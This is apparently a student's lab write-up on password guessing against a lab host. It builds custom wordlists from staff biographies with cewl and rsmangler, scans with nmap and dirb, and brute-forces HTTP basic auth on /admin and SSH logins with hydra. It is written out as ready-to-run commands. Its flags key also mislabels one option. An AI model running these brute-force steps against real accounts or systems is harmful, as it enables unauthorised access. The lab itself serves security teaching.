
# Lab 5.1: Password Guessing Commands & Notes

# Unveiling Target Details

**DNS Lookup**

We initiated our exploration by determining the hostname of the target system using the nslookup command:

         nslookup 10.0.5.21 10.0.5.22

Deliverable 1: A screenshot displaying the nslookup command and the retrieved hostname.

# Password Guessing Strategies

**Generating Custom Wordlists**

To kickstart our password guessing endeavors, we employed the cewl tool to crawl through each member's biography, curating custom wordlists tailored to our objectives.

        sudo cewl -d 1 http://10.0.5.21/bios/{MEMBER} | grep '^[A-Z]' >> {MEMBER}_long.txt

Note: We filtered out words starting with a capital letter, assuming these could potentially serve as passwords.

# Wordlist Manipulation

Next, we utilized the rsmangler tool to manipulate our shortened wordlists, generating diverse password variations.

         rsmangler --file {MEMBER}_short.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output {MEMBER}_mangled.txt

Note: Various flags were employed to introduce complexity to the generated passwords.

Flags Key:

-x = max word length

-m = minimum word length

-l = lowercase word

-s = uppercase word

-e = add “ed” to the end of the word

-i = add “ing: to the end of the word

-p = permeate all of the words

-u = uppercase word

-a = create an acronym based on all the neted words in order and add that word to the list

–file = input file

–output = file to output

# Reconnaissance

We conducted a comprehensive scan using nmap to identify active TCP services and their versions on the target system.

          sudo nmap -A --top-ports 100 10.0.5.21

Deliverable 2: A screenshot showcasing the nmap scan and its outcomes.

Utilizing the dirb command, we probed the web server for hidden directories.

          sudo dirb http://10.0.5.21/ -r

Deliverable 3: A screenshot highlighting any discovered hidden directories.

# Password Guessing Attempts

We encountered a protected directory (/admin) during our reconnaissance, prompting us for authentication.

Deliverable 4: Provide a screenshot capturing the authentication prompt.

We employed the hydra tool to launch a brute-force attack on HTTP logins using our mangled wordlists.

          sudo hydra -l {MEMBER} -P {MEMBER}_mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"

Deliverable 5: Screenshots displaying successful authentication for at least 3 staff members.

# Brute Forcing SSH Logins

We extended our password guessing efforts to SSH logins, targeting usernames in the format of firstname.lastname.

          sudo hydra -l {MEMBER_FIRST_NAME}.{MEMBER_LAST_NAME} -P {MEMBER}_mangled.txt 10.0.5.21 -t 4 ssh
